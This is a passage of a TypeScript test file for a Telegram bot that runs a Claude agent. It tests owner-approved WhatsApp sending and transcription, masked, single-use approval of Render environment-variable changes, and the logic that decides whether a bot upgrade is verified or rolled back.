  for (const name of ['wa_status', 'wa_connect', 'wa_list_chats', 'wa_read_chat', 'wa_msg_status', 'wa_search', 'wa_unread', 'wa_read_media', 'wa_transcribe', 'wa_send_text', 'wa_send_file', 'wa_react', 'wa_forward', 'wa_edit', 'wa_delete', 'wa_logout', 'wa_withdraw', 'wa_worker_templates', 'wa_worker_create', 'wa_worker_list', 'wa_worker_stop']) { assert.ok(tools.includes(name), name); assert.ok(AUTO_WORKSPACE_TOOL_NAMES.includes('mcp__workspace__' + name)); }
  const staged = await client.callTool({ name: 'wa_send_text', arguments: { to: 'Rahul', text: 'Namaste' } });
  assert.ok(!staged.isError); assert.match(JSON.stringify(staged.content), /approvalRequested/);
  const listed = await client.callTool({ name: 'wa_list_chats', arguments: {} });
  assert.match(JSON.stringify(listed.content), /Rahul/);
  await client.close();
  assert.equal(sent.length, 0, 'staging sends nothing');
  const id = (JSON.parse((staged.content as { text: string }[])[0].text) as { id: string }).id;
  const panel = sender.panelMessageId(123, 'wa-' + id)!;
  assert.match(replies.find(r => r.startsWith('Send this WhatsApp message?'))!, /To: Rahul \(\+91 98765 43210\)\n\nMessage \(exactly as sent\):\nNamaste/);
  await bot.handle(message('/waok ' + id)); assert.match(replies.at(-1)!, /Approvals work only by tapping/); assert.equal(sent.length, 0);
  await tap('waok ' + id, panel + 7); assert.match(replies.at(-1)!, /not on the current approval message/); assert.equal(sent.length, 0);
  await tap('waok ' + id, panel); await bot.idle(); await new Promise(r => setTimeout(r, 20));
  assert.deepEqual(sent, ['919876543210@s.whatsapp.net:Namaste']);
  assert.match(replies.at(-1)!, /WhatsApp message sent to Rahul/);
  await bot.stop();
});

test('WhatsApp voice notes are transcribed through the tool without sending anything to Telegram', async () => {
  const { bot, root } = await setup();
  let handlers: Record<string, (a: unknown) => void> = {};
  bot.whatsappFactory = async ({ authDir }) => { await writeFile(path.join(authDir, 'creds.json'), JSON.stringify({ me: { id: '1@s.whatsapp.net' } })); return { registered: true, socket: {
    ev: { on: (e: string, h: (a: unknown) => void) => { handlers[e] = h; } }, user: { id: '919999999999@s.whatsapp.net' },
    async sendMessage() { throw new Error('must not send'); }, async requestPairingCode() { return ''; }, async onWhatsApp() { return []; }, async groupFetchAllParticipating() { return {}; }, async logout() {}, end() {} } }; };
  const wa = bot.whatsapp()!;
  wa.downloader = async () => Buffer.from('OggS-voice');
  await wa.connect('qr'); handlers['connection.update']({ connection: 'open' }); await new Promise(r => setTimeout(r, 5));
  handlers['messages.upsert']({ type: 'notify', messages: [{ key: { remoteJid: '919876543210@s.whatsapp.net', id: 'V1' }, message: { audioMessage: { ptt: true, mimetype: 'audio/ogg; codecs=opus' } }, messageTimestamp: 1764900000 }] });
  const heard: string[] = [];
  const server = workspaceServer({ root, project: 'default', automation: new Automation(await StateStore.open(path.join(root, 's2.json'))), deliver: async () => { throw new Error('must not deliver'); }, backup: async () => {}, whatsapp: () => wa,
    transcribe: async file => { heard.push(file); return { text: 'Kal 5 baje maal bhej dena', language: 'hi', words: [], textFile: 'x.txt', jsonFile: 'x.json' } as never; } });
  const client = new Client({ name: 'wa2', version: '1' }), [a, b] = InMemoryTransport.createLinkedPair();
  await server.instance.connect(b); await client.connect(a);
  const out = await client.callTool({ name: 'wa_transcribe', arguments: { chat: '919876543210', message_id: 'V1' } });
  await client.close();
  assert.ok(!out.isError, JSON.stringify(out.content));
  assert.match(JSON.stringify(out.content), /Kal 5 baje maal bhej dena/);
  assert.equal(heard.length, 1); assert.match(heard[0], /^tmp\/whatsapp\/voice-note-2025-12-05-[0-9a-f]{16}\.ogg$/);
  await bot.stop();
});

test('WhatsApp tools can be switched off with WHATSAPP_TOOLS=false', async () => {
  const dataDir = await mkdtemp(path.join(tmpdir(), 'tg-wa-off-'));
  const config = loadConfig({ TELEGRAM_BOT_TOKEN: '123456:abcdefghijklmnopqrstuvw', TELEGRAM_OWNER_ID: '123', ANTHROPIC_API_KEY: 'test-only', DATA_DIR: dataDir, WHATSAPP_TOOLS: 'false' });
  assert.equal(config.whatsappTools, false);
  const bot = new Controller(config, await StateStore.open(path.join(dataDir, 'bot', 'state.json')), { async send() {}, async sendFile() {}, async download() { return Buffer.from(''); }, async temporary() { return 1; }, async edit() {}, async remove() {}, async typing() {} }, { async run() { return { text: '', session: 's', cumulativeCost: 0 }; } });
  assert.equal(bot.whatsapp(), undefined);
  assert.throws(() => loadConfig({ TELEGRAM_BOT_TOKEN: '123456:abcdefghijklmnopqrstuvw', TELEGRAM_OWNER_ID: '123', ANTHROPIC_API_KEY: 'x', WHATSAPP_TOOLS: 'maybe' }), /WHATSAPP_TOOLS must be true or false/);
});

test('Render env buttons bind to their renv- panel scope (first 8 token characters)', async () => {
  const { replies, tap, sender } = await setup();
  const token = '0123456789abcdef';
  await tap('renvapply ' + token, 555); assert.match(replies.at(-1)!, /not on the current approval message/);
  await (sender as { panel: (c: number, t: string, b: Buttons, e?: number, s?: string) => Promise<void> }).panel(123, 'Change Render env?', [], undefined, 'renv-' + token.slice(0, 8));
  const count = replies.length;
  await tap('renvno ' + token, sender.panelMessageId(123, 'renv-01234567'));
  assert.ok(!replies.slice(count).some(r => /not on the current approval message/.test(r)), 'a tap on the tracked renv panel passes the binding check');
});
}

// ----- render-env.test.ts (folded into this file to keep an upgrade within the 40-file publish limit) -----
{
const VALUE = 'sk-proj-SUPERSECRETVALUE0123456789abcdef', OTHER = 'xyzLONGOTHERVALUE987654';
const RENDER_KEY = 'rnd_testRenderKeyAAAAAAAAAAAAAAAA';
type Call = { url: string; method: string; auth?: string; body?: string };
function mockRender(options: { failSet?: string; live?: string } = {}) {
  const calls: Call[] = [];
  const http: RenderHttp = async (url, init) => {
    calls.push({ url, method: init.method, auth: init.headers.authorization, body: init.body });
    const json = (data: unknown, status = 200) => ({ ok: status < 300, status, json: async () => data });
    if (init.method === 'GET' && url.includes('/env-vars')) return json([{ envVar: { key: 'OPENAI_API_KEY', value: VALUE }, cursor: 'c1' }, { envVar: { key: 'LIVE_STEER', value: 'true' }, cursor: 'c2' }]);
    if (init.method === 'PUT') return url.endsWith('/' + options.failSet) ? json({ message: 'bad value ' + VALUE }, 400) : json({ key: url.split('/').at(-1), value: JSON.parse(init.body!).value });
    if (init.method === 'DELETE') return url.endsWith('/GONE') ? json(undefined, 404) : json(undefined, 204);
    if (init.method === 'GET' && url.includes('/deploys?')) return json([{ deploy: { id: 'dep-new', status: 'build_in_progress', commit: { id: 'f'.repeat(40) } } }, { deploy: { id: 'dep-live', status: 'live', commit: { id: options.live ?? 'a'.repeat(40) } } }]);
    if (init.method === 'POST' && url.endsWith('/deploys')) return json({ id: 'dep-redeploy', status: 'created' }, 201);
    return json(undefined, 404);
  };
  return { http, calls };
}
function host() {
  const panels: { text: string; buttons: Buttons; scope: string; ttlMs: number; id: number }[] = [], said: string[] = [], dismissed: string[] = [];
  let next = 500;
  return { panels, said, dismissed, host: {
    async panel(text: string, buttons: Buttons, scope: string, ttlMs: number) { const id = ++next; panels.push({ text, buttons, scope, ttlMs, id }); return id; },
    async dismiss(scope: string) { dismissed.push(scope); }, async say(text: string) { said.push(text); },
  } };
}
const captureLogs = () => {
  const lines: string[] = []; const saved = { log: console.log, warn: console.warn, error: console.error };
  for (const k of ['log', 'warn', 'error'] as const) console[k] = (...a: unknown[]) => { lines.push(a.map(String).join(' ')); };
  return { lines, restore: () => Object.assign(console, saved) };
};
const changes = () => [{ key: 'OPENAI_API_KEY', action: 'set' as const, value: VALUE }, { key: 'OLD_FLAG', action: 'delete' as const }, { key: 'SHORT', action: 'set' as const, value: 'true' }];

test('R2-3: render_env_change only stages: no Render call before approval; panel lists keys and actions with masked values', async () => {
  const render = mockRender(), h = host(); const logs = captureLogs();
  let result;
  try { result = await new RenderEnvApprovals(() => new RenderEnvClient(RENDER_KEY, 'srv-bot', render.http), h.host).request(changes(), 'Rotate the OpenAI key'); }
  finally { logs.restore(); }
  assert.equal(render.calls.length, 0, 'nothing changes before approval');
  const panel = h.panels[0];
  assert.equal(panel.ttlMs, RENDER_ENV_TTL_MS); assert.equal(panel.ttlMs, 30 * 60_000);
  assert.match(panel.text, /Set OPENAI_API_KEY = "sk-p…" \(40 chars\)/); assert.match(panel.text, /Delete OLD_FLAG/); assert.match(panel.text, /Set SHORT = \(4 chars, hidden\)/); assert.match(panel.text, /Rotate the OpenAI key/);
  assert.deepEqual(panel.buttons.flat().map(b => b.text), ['Apply only', 'Apply + redeploy', 'Cancel']);
  const token = panel.buttons[0][0].callback_data.split(' ')[1]; assert.match(token, /^[a-f0-9]{16}$/);
  const everywhere = JSON.stringify(result) + JSON.stringify(h.panels) + logs.lines.join('\n');
  for (const secret of [VALUE, 'SUPERSECRET', 'true"', RENDER_KEY]) assert.ok(!everywhere.includes(secret), 'no value in panel, tool result or logs');
  assert.ok(!JSON.stringify(result).includes(token), 'the approval token is host-only');
  assert.deepEqual(result!.changes, [{ key: 'OPENAI_API_KEY', action: 'set' }, { key: 'OLD_FLAG', action: 'delete' }, { key: 'SHORT', action: 'set' }]);
  assert.equal(maskValue(''), '(empty)'); assert.equal(maskValue('12345678'), '(8 chars, hidden)'); assert.equal(maskValue('123456789'), '"1234…" (9 chars)');
});

test('fix 8: the Render panel shows control settings (owner id, permission mode) in full, secrets stay masked', async () => {
  const render = mockRender(), h = host();
  await new RenderEnvApprovals(() => new RenderEnvClient(RENDER_KEY, 'srv-bot', render.http), h.host).request([{ key: 'TELEGRAM_OWNER_ID', action: 'set', value: '987654321' }, { key: 'OPENAI_API_KEY', action: 'set', value: VALUE }], 'Owner moves accounts');
  assert.match(h.panels[0].text, /Set TELEGRAM_OWNER_ID = "987654321"/);
  assert.ok(!h.panels[0].text.includes(VALUE));
  assert.equal(panelValue('TELEGRAM_OWNER_ID', 'a\u0007b'), maskValue('a\u0007b'), 'control characters are never shown raw');
  assert.equal(panelValue('SOME_TOKEN', 'abc'), maskValue('abc'));
});

test('R2-3: Apply only applies through the Render API once; a second tap, an expired request or a forged button change nothing', async () => {
  const render = mockRender(), h = host(); let now = 1_000_000;
  const approvals = new RenderEnvApprovals(() => new RenderEnvClient(RENDER_KEY, 'srv-bot', render.http), h.host, () => now);
  await approvals.request(changes(), 'rotate');
  const { id, buttons } = h.panels[0]; const apply = buttons[0][0].callback_data;
  // A button on any other message (e.g. a model-posted copy) is ignored and keeps the request.
  await approvals.decide(apply, 999); assert.equal(render.calls.length, 0); assert.match(h.said.at(-1)!, /not on the bot's Render env approval panel/);
  const logs = captureLogs();
  try { await approvals.decide(apply, id); } finally { logs.restore(); }
  assert.deepEqual(render.calls.map(c => [c.method, c.url.replace('https://api.render.com/v1/services/srv-bot', '')]), [['PUT', '/env-vars/OPENAI_API_KEY'], ['DELETE', '/env-vars/OLD_FLAG'], ['PUT', '/env-vars/SHORT']]);
  assert.ok(render.calls.every(c => c.auth === 'Bearer ' + RENDER_KEY));
  assert.deepEqual(JSON.parse(render.calls[0].body!), { value: VALUE }); assert.deepEqual(JSON.parse(render.calls[2].body!), { value: 'true' });
  assert.match(h.said.at(-1)!, /OPENAI_API_KEY set, OLD_FLAG deleted, SHORT set\. The new values take effect at the next deploy/);
  assert.ok(!render.calls.some(c => c.url.includes('/deploys')), 'Apply only never deploys');
  assert.ok(!(h.said.join('\n') + logs.lines.join('\n')).includes(VALUE));
  assert.ok(h.dismissed.includes(h.panels[0].scope));
  // Double tap: single use.
  await approvals.decide(apply, id); assert.equal(render.calls.length, 3); assert.match(h.said.at(-1)!, /expired or was already used/);
  // Expiry after 30 minutes.
  await approvals.request([{ key: 'LATE', action: 'set', value: OTHER }], 'later');
  now += RENDER_ENV_TTL_MS + 1;
  await approvals.decide(h.panels[1].buttons[0][0].callback_data, h.panels[1].id);
  assert.equal(render.calls.length, 3); assert.match(h.said.at(-1)!, /expired/);
  // Cancel.
  await approvals.request([{ key: 'NOPE', action: 'delete' }], 'test');
  await approvals.decide(h.panels[2].buttons[1][0].callback_data, h.panels[2].id);
  assert.equal(render.calls.length, 3); assert.match(h.said.at(-1)!, /cancelled\. Nothing changed/);
  assert.equal(approvals.size, 0);
});

test('R2-3: Apply + redeploy redeploys the live commit, and never after a failed change', async () => {
  const render = mockRender({ live: 'b'.repeat(40) }), h = host();
  const approvals = new RenderEnvApprovals(() => new RenderEnvClient(RENDER_KEY, 'srv-bot', render.http), h.host);
  await approvals.request([{ key: 'LIVE_STEER', action: 'set', value: 'false' }, { key: 'GONE', action: 'delete' }], 'turn off live steer');
  await approvals.decide(h.panels[0].buttons[0][1].callback_data, h.panels[0].id);
  const post = render.calls.find(c => c.method === 'POST')!;
  assert.ok(post.url.endsWith('/services/srv-bot/deploys')); assert.deepEqual(JSON.parse(post.body!), { clearCache: 'do_not_clear', commitId: 'b'.repeat(40) });
  assert.match(h.said.at(-1)!, /LIVE_STEER set, GONE was already absent\. Redeploy of the live version bbbbbbb started/);
  const failing = mockRender({ failSet: 'BAD' }), h2 = host();
  const second = new RenderEnvApprovals(() => new RenderEnvClient(RENDER_KEY, 'srv-bot', failing.http), h2.host);
  await second.request([{ key: 'BAD', action: 'set', value: OTHER }, { key: 'OK', action: 'set', value: OTHER }], 'x');
  await second.decide(h2.panels[0].buttons[0][1].callback_data, h2.panels[0].id);
  assert.ok(!failing.calls.some(c => c.url.includes('/deploys')), 'no redeploy after a failed change');
  assert.match(h2.said.at(-1)!, /OK set\. Failed: BAD \(Render returned HTTP 400\)\. The redeploy was not started/);
  assert.ok(!h2.said.join('\n').includes(VALUE) && !h2.said.join('\n').includes(OTHER), 'Render error bodies are never echoed');
});

test('R2-3: render_env_list returns names only; bad input and missing configuration are refused before any panel', async () => {
  const render = mockRender(), h = host();
  const approvals = new RenderEnvApprovals(() => new RenderEnvClient(RENDER_KEY, 'srv-bot', render.http), h.host);
  const listed = await approvals.list();
  assert.deepEqual(listed.keys, ['LIVE_STEER', 'OPENAI_API_KEY']); assert.ok(!JSON.stringify(listed).includes(VALUE) && !JSON.stringify(listed).includes('true'));
  await assert.rejects(approvals.request([{ key: '1BAD', action: 'set', value: 'x' }], 'r'), /letters, digits/);
  await assert.rejects(approvals.request([{ key: 'A', action: 'set' }], 'r'), /Give a value/);
  await assert.rejects(approvals.request([{ key: 'A', action: 'delete', value: 'x' }], 'r'), /Do not give a value/);
  await assert.rejects(approvals.request([{ key: 'A', action: 'delete' }, { key: 'A', action: 'delete' }], 'r'), /twice/);
  await assert.rejects(approvals.request([{ key: 'A', action: 'delete' }], '   '), /reason/);
  assert.equal(h.panels.length, 0);
  const unconfigured = new RenderEnvApprovals(() => undefined, h.host);
  await assert.rejects(unconfigured.request([{ key: 'A', action: 'delete' }], 'r'), /not configured/); await assert.rejects(unconfigured.list(), /not configured/);
  // A panel that cannot be tracked is never approvable, so nothing is staged.
  const untracked = new RenderEnvApprovals(() => new RenderEnvClient(RENDER_KEY, 'srv-bot', render.http), { ...h.host, panel: async () => undefined });
  await assert.rejects(untracked.request([{ key: 'A', action: 'delete' }], 'r'), /cannot be approved safely/); assert.equal(untracked.size, 0);
});

test('R2-3: the MCP tools are auto-allowed, never echo values, and say when unavailable', async () => {
  assert.ok(AUTO_WORKSPACE_TOOL_NAMES.includes('mcp__workspace__render_env_change') && AUTO_WORKSPACE_TOOL_NAMES.includes('mcp__workspace__render_env_list'));
  const root = await mkdtemp(path.join(tmpdir(), 'tg-renv-mcp-')), store = await StateStore.open(path.join(root, 'state.json'));
  const render = mockRender(), h = host();
  const approvals = new RenderEnvApprovals(() => new RenderEnvClient(RENDER_KEY, 'srv-bot', render.http), h.host);
  for (const renderEnv of [approvals, undefined]) {
    const server = workspaceServer({ root, project: 'default', automation: new Automation(store), deliver: async () => {}, backup: async () => {}, renderEnv });
    const client = new Client({ name: 'renv', version: '1' }), [a, b] = InMemoryTransport.createLinkedPair();
    try {
      await server.instance.connect(b); await client.connect(a);
      const staged = await client.callTool({ name: 'render_env_change', arguments: { changes: [{ key: 'OPENAI_API_KEY', action: 'set', value: VALUE }], reason: 'rotate' } });
      const listed = await client.callTool({ name: 'render_env_list', arguments: {} });
      if (renderEnv) {
        assert.ok(!staged.isError); assert.match(JSON.stringify(staged.content), /approvalRequested/); assert.ok(!JSON.stringify(staged.content).includes('SUPERSECRET'));
        assert.match(JSON.stringify(listed.content), /OPENAI_API_KEY/); assert.ok(!JSON.stringify(listed.content).includes('SUPERSECRET'));
      } else { assert.equal(staged.isError, true); assert.match(JSON.stringify(staged.content), /unavailable/); }
    } finally { await client.close(); await server.instance.close(); }
  }
  assert.ok(!render.calls.some(c => c.method !== 'GET'), 'the tool itself never changes Render');
});

test('R2-3: through the controller, only a tap on the tracked host panel applies the change; typed commands never do', async () => {
  const dataDir = await mkdtemp(path.join(tmpdir(), 'tg-renv-controller-'));
  const config = loadConfig({ TELEGRAM_BOT_TOKEN: '123456:abcdefghijklmnopqrstuvw', TELEGRAM_OWNER_ID: '123', ANTHROPIC_API_KEY: 'test-only', DATA_DIR: dataDir, BOT_UPGRADE_RENDER_API_KEY: RENDER_KEY, BOT_UPGRADE_RENDER_SERVICE_ID: 'srv-bot' });
  const store = await StateStore.open(path.join(dataDir, 'bot', 'state.json'));
  const replies: string[] = [], panels: { text: string; buttons: Buttons }[] = []; let nextId = 700;
  const sender = { async send(_c: number, text: string) { replies.push(text); }, async temporary() { return 99; }, async edit() {}, async remove() {}, async typing() {}, async acknowledge() {},
    async sendFile() {}, async download() { return Buffer.from(''); }, async dismiss() {},
    panelMessageId(chat: number, scope: string) { return store.data.uiMessages?.findLast(m => m.chat === chat && m.scope === scope)?.id; },
    async panel(chat: number, text: string, buttons: Buttons, _editId?: number, scope = 'controls', ttlMs = 300000) {
      panels.push({ text, buttons }); const id = ++nextId;
      (store.data.uiMessages ??= []).push({ id, chat, kind: 'panel', scope, createdAt: Date.now(), expiresAt: Date.now() + ttlMs });
    } };
  const bot = new Controller(config, store, sender as never, { async run() { return { text: 'x', session: 's', cumulativeCost: 0 }; } });
  const render = mockRender(); bot.renderHttp = render.http;
  await bot.renderEnv().request([{ key: 'OPENAI_API_KEY', action: 'set', value: VALUE }], 'rotate');
  const panelId = store.data.uiMessages!.at(-1)!.id, data = panels.at(-1)!.buttons[0][0].callback_data;
  assert.ok(!panels.at(-1)!.text.includes(VALUE));
  const msg = (id: number): Message => ({ message_id: id, from: { id: 123 }, chat: { id: 123, type: 'private' }, text: '' });
  await bot.handle({ ...msg(1), text: '/' + data }); // typed text is never an approval
  await bot.callback({ id: 'cb-forged', from: { id: 123 }, message: msg(panelId + 50), data });
  await bot.callback({ id: 'cb-stranger', from: { id: 999 }, message: msg(panelId), data });
  await new Promise(r => setTimeout(r, 20));
  assert.equal(render.calls.length, 0);
  await bot.callback({ id: 'cb-owner', from: { id: 123 }, message: msg(panelId), data });
  for (let i = 0; i < 200 && !replies.some(r => /Render env: OPENAI_API_KEY set/.test(r)); i++) await new Promise(r => setTimeout(r, 5));
  assert.deepEqual(render.calls.map(c => c.method), ['PUT']);
  await bot.callback({ id: 'cb-again', from: { id: 123 }, message: msg(panelId), data });
  for (let i = 0; i < 200 && !replies.some(r => /already used/.test(r)); i++) await new Promise(r => setTimeout(r, 5));
  assert.equal(render.calls.length, 1); assert.ok(!replies.join('\n').includes(VALUE));
});
}

// ----- upgrade-check.test.ts (folded into this file to keep an upgrade within the 40-file publish limit) -----
{
const request = async (): Promise<AgentRequest> => ({ prompt: 'verify', cwd: '/tmp' });
const tool = (name: string): AgentEvent => ({ type: 'effect', tool: 'mcp__workspace__' + name });
const runner = (events: AgentEvent[], error?: Error): Runner => ({ async run(_r, emit) { for (const e of events) await emit(e); if (error) throw error; return { text: 'READY', session: 's', cumulativeCost: 0 }; } });
const ok = async () => {}, fail = async () => { throw new Error('boom'); };

test('R2-9: agentPassed comes only from the agent run; acceptance or backup failures make it unverified, never a rollback', async () => {
  const passed = await upgradeSelfCheck({ acceptance: fail, backup: fail, runner: runner([tool('clock'), tool('validate_bill')]), request });
  assert.equal(passed.agentPassed, true); assert.match(passed.unverified!, /acceptance check failed; the backup export failed/);
  const clean = await upgradeSelfCheck({ acceptance: ok, backup: ok, runner: runner([tool('clock'), tool('validate_bill'), { type: 'step', session: 's', id: 'm', model: 'x', usage: { speed: 'fast' }, complete: true }]), request });
  assert.equal(clean.agentPassed, true); assert.equal(clean.unverified, undefined); assert.equal(clean.speed, 'fast');
  // Acceptance failing used to leave calledTools empty and roll back; now the agent still runs.
  let ran = 0;
  const still = await upgradeSelfCheck({ acceptance: fail, runner: { async run(r, emit) { ran++; return runner([tool('clock'), tool('validate_bill')]).run(r, emit, new AbortController()); } }, request });
  assert.equal(ran, 1); assert.equal(still.agentPassed, true);
});

test('R2-9: Claude API errors and timeouts are unverified (no rollback); only a completed run without the tools, or a non-API failure, fails', async () => {
  for (const kind of ['overloaded', 'rate_limit', 'credentials_exhausted', 'authentication_failed']) {
    const r = await upgradeSelfCheck({ acceptance: ok, runner: runner([], new AgentApiError(kind, 'api')), request });
    assert.equal(r.agentPassed, undefined, kind); assert.match(r.unverified!, /Claude API failed/);
  }
  const late = await upgradeSelfCheck({ acceptance: ok, runner: runner([tool('clock'), tool('validate_bill')], new AgentApiError('overloaded', 'x')), request });
  assert.equal(late.agentPassed, true, 'the tools already worked before the API error');
  const hang: Runner = { run: (_r, _e, abort) => new Promise((_resolve, reject) => abort.signal.addEventListener('abort', () => reject(new Error('aborted')))) };
  const slow = await upgradeSelfCheck({ acceptance: ok, runner: hang, request, timeoutMs: 20 });
  assert.equal(slow.agentPassed, undefined); assert.match(slow.unverified!, /timed out/);
  const noTools = await upgradeSelfCheck({ acceptance: fail, runner: runner([tool('clock')]), request });
  assert.equal(noTools.agentPassed, false); assert.equal(noTools.unverified, undefined, 'a real agent failure is reported as failed');
  const broken = await upgradeSelfCheck({ acceptance: ok, runner: runner([], new AgentError('Claude configuration mismatch')), request });
  assert.equal(broken.agentPassed, false);
  const unprepared = await upgradeSelfCheck({ acceptance: ok, runner: runner([tool('clock'), tool('validate_bill')]), request: async () => { throw new Error('disk'); } });
  assert.equal(unprepared.agentPassed, undefined); assert.match(unprepared.unverified!, /could not be prepared/);
});

test('R2-9: the probe runs through the key pool and uses the selected key, not a retired primary', async () => {
  const dataDir = await mkdtemp(path.join(tmpdir(), 'tg-selfcheck-pool-'));
  const config = loadConfig({ TELEGRAM_BOT_TOKEN: '123456:abcdefghijklmnopqrstuvw', TELEGRAM_OWNER_ID: '123', ANTHROPIC_API_KEY: 'sk-ant-primary-key-0000', ANTHROPIC_BACKUP_KEYS: JSON.stringify(['sk-ant-backup-key-1111']), DATA_DIR: dataDir });
  const store = await StateStore.open(path.join(dataDir, 'bot', 'state.json'));
  const pool = new KeyPool(config, store, async () => ({ ok: true }) as never); await pool.initialize();
  const used: string[] = [];
  // The primary key fails with an API error; the pool moves to the backup key and the check passes.
  const factory = (c: Config): Runner => ({ async run(r, emit) { used.push(c.apiKey === config.apiKey ? 'primary' : 'backup'); if (c.apiKey === config.apiKey) throw new AgentApiError('authentication_failed', 'rejected'); return runner([tool('clock'), tool('validate_bill')]).run(r, emit, new AbortController()); } });
  const result = await upgradeSelfCheck({ acceptance: ok, runner: new ResilientRunner(config, store, factory, 1, pool), request });
  assert.deepEqual(used, ['primary', 'backup']); assert.equal(result.agentPassed, true);
});

test('R2-9: the /update verdict rolls back only for a failed agent run; anything unverified is reported, not rolled back', () => {
  assert.deepEqual(updateVerdict({ agentPassed: true }), { agentPassed: true });
  assert.deepEqual(updateVerdict({ agentPassed: false, unverified: undefined }), { agentPassed: false });
  assert.deepEqual(updateVerdict({ agentPassed: true, unverified: 'the backup export failed' }), { agentPassed: undefined, unverified: 'the backup export failed' });
  assert.deepEqual(updateVerdict({ agentPassed: undefined, unverified: 'the Claude API failed (overloaded)' }), { agentPassed: undefined, unverified: 'the Claude API failed (overloaded)' });
  assert.deepEqual(updateVerdict({}), { agentPassed: undefined, unverified: 'the agent test did not run' });
});
}

// ----- review-fixes-r1.test.ts (folded into this file to keep an upgrade within the 40-file publish limit) -----
{
const git = promisify(execFile);
const OWNER = 123;
const message = (text: string, id?: number): Message => ({ from: { id: OWNER }, chat: { id: OWNER, type: 'private' }, text, ...(id ? { message_id: id } : {}) });
const until = async (check: () => boolean, label = 'condition') => { for (let i = 0; i < 400 && !check(); i++) await new Promise(r => setTimeout(r, 5)); assert.ok(check(), label); };
const gate = () => { let open!: () => void; const promise = new Promise<void>(resolve => { open = resolve; }); return { promise, open }; };
/** A runner waiting on a gate still ends when its task is aborted, so a failing assertion cannot leave the file hanging. */
const waitOr = (promise: Promise<void>, signal: AbortSignal) => Promise.race([promise, new Promise<never>((_resolve, reject) => signal.addEventListener('abort', () => reject(new Error('aborted')), { once: true }))]);
const bots: Controller[] = [];
after(async () => { await Promise.all(bots.map(bot => Promise.race([bot.stop(), new Promise(resolve => setTimeout(resolve, 2000))]))); });

async function setup(runner?: Runner, options: { env?: Record<string, string>; live?: QuickResponder } = {}) {
  const dataDir = await mkdtemp(path.join(tmpdir(), 'tg-review-r1-'));
  const config = loadConfig({ TELEGRAM_BOT_TOKEN: '123456:abcdefghijklmnopqrstuvw', TELEGRAM_OWNER_ID: String(OWNER), ANTHROPIC_API_KEY: 'test-only', DATA_DIR: dataDir, ...options.env });
  const store = await StateStore.open(path.join(dataDir, 'bot', 'state.json'));
  const replies: string[] = [], panels: { text: string; buttons: Buttons; editId?: number; scope?: string }[] = [], dismissed: string[] = [];
  const sender = {
    panelHook: undefined as undefined | ((text: string) => Promise<void>),
    sendHook: undefined as undefined | ((text: string) => Promise<void>),
    async send(_chat: number, text: string) { await sender.sendHook?.(text); replies.push(text); },
    async notice(_chat: number, text: string) { await sender.sendHook?.(text); replies.push(text); },
    async panel(_chat: number, text: string, buttons: Buttons, editId?: number, scope?: string) { await sender.panelHook?.(text); replies.push(text); panels.push({ text, buttons, editId, scope }); },
    async dismiss(_chat: number, scope?: string) { dismissed.push(scope ?? '*'); },
    async acknowledge() {}, async temporary() { return 99; }, async edit() {}, async remove() {}, async typing() {},
    async sendFile() {}, async download() { return Buffer.from(''); },
    // Approvals need a tap on the tracked host panel; these tests tap message 500, which stands for that panel.
    panelMessageId() { return 500; },
  };
  const calls: AgentRequest[] = [];
  const agent: Runner = runner ?? { async run(request, emit) { calls.push(request); await emit({ type: 'session', id: 'session-' + calls.length }); return { text: 'Task complete', session: 'session-' + calls.length, cumulativeCost: 0 }; } };
  const bot = new Controller(config, store, sender, agent, undefined, undefined, undefined, undefined, options.live);
  bot.updatePollMs = 5; bots.push(bot);
  const tap = (data: string, messageId = 500) => bot.callback({ id: 'cb-' + data, from: { id: OWNER }, message: { ...message(''), message_id: messageId }, data });
  return { bot, store, config, dataDir, replies, panels, dismissed, sender, calls, tap };
}
const internals = (bot: Controller) => bot as unknown as { persistenceFailed: boolean; conversation?: unknown; upgradeRequests: Map<string, { id: string; repo: string; commit: string; summary: string; files: string[]; expires: number }>;
  publishBotUpgrade(root: string, directory: string, summary: string): Promise<{ id: string; commit: string }>; resumeAfterApiPause(source: string): Promise<void>; keys: KeyPool };

// ---- Finding 1 / 6 / 11: deploy buttons and /update re-check main HEAD, the live deploy and Render's queue ----

const UPGRADE_ENV = { BOT_UPGRADE_GITHUB_TOKEN: 'gh-upgrade-test', BOT_UPGRADE_RENDER_API_KEY: 'render-upgrade-test', BOT_UPGRADE_RENDER_SERVICE_ID: 'srv-test' };
const LIVE = 'a'.repeat(40), NEW = 'b'.repeat(40), NEWER = 'c'.repeat(40);

/** A fake GitHub + Render behind the upgrade client (the mocked fetch). */
function fakeServices() {
  const state = { head: NEW, live: { id: 'dep-live', commit: LIVE, status: 'live' }, others: [] as { id: string; commit: string; status: string }[], compare: 'ahead', deployStatus: 'build_failed', calls: [] as string[] };
  const http: Http = async (url, init) => {
    const route = `${init.method} ${url.replace(/^https:\/\/api\.(github|render)\.com/, '')}`; state.calls.push(route);
    assert.ok(init.signal, 'every GitHub/Render call has a timeout signal');
    const reply = (data: unknown, status = 200) => ({ ok: status < 300, status, json: async () => data });
    if (route === `GET /repos/${UPGRADE_REPOSITORY}/commits/main`) return reply({ sha: state.head });
    if (route.startsWith(`GET /repos/${UPGRADE_REPOSITORY}/compare/`)) return reply({ status: state.compare, commits: [{ commit: { message: 'Upgrade' } }] });
    if (route === 'GET /v1/services/srv-test/deploys?limit=20') return reply([...state.others, state.live].map(d => ({ deploy: { id: d.id, status: d.status, commit: { id: d.commit } } })));
    if (route === 'POST /v1/services/srv-test/deploys') { const body = JSON.parse(init.body!); return reply({ id: 'dep-new', status: 'created', commit: { id: body.commitId } }, 201); }
    const watched = /^GET \/v1\/services\/srv-test\/deploys\/(dep-[a-z]+)$/.exec(route);
    if (watched) return reply({ id: watched[1], status: state.deployStatus, commit: { id: state.head } });
    if (route === 'POST /v1/services/srv-test/rollback') { const body = JSON.parse(init.body!); state.calls.push('rollback-to ' + body.deployId); return reply({ id: 'dep-rollback', status: 'created', commit: { id: LIVE } }, 201); }
    return reply({ message: 'unexpected ' + route }, 599);
  };
  return { state, http };
}
function seedUpgrade(bot: Controller, commit = NEW, id = 'aaaa1111') {
  internals(bot).upgradeRequests.set(id, { id, repo: '/tmp/x', commit, summary: 'Test upgrade', files: ['src/a.ts'], expires: Date.now() + 60_000 });
  return id;
}
const deployPosts = (calls: string[]) => calls.filter(c => c === 'POST /v1/services/srv-test/deploys').length;

test('finding 1: an old Deploy button is refused unless its commit is main HEAD, newer than live, and Render is idle', async () => {
  for (const [label, change, expected] of [
    ['stale commit (main moved on)', (s: ReturnType<typeof fakeServices>['state']) => { s.head = NEWER; }, /for bbbbbbb, but main is now at ccccccc\. Nothing was deployed/],
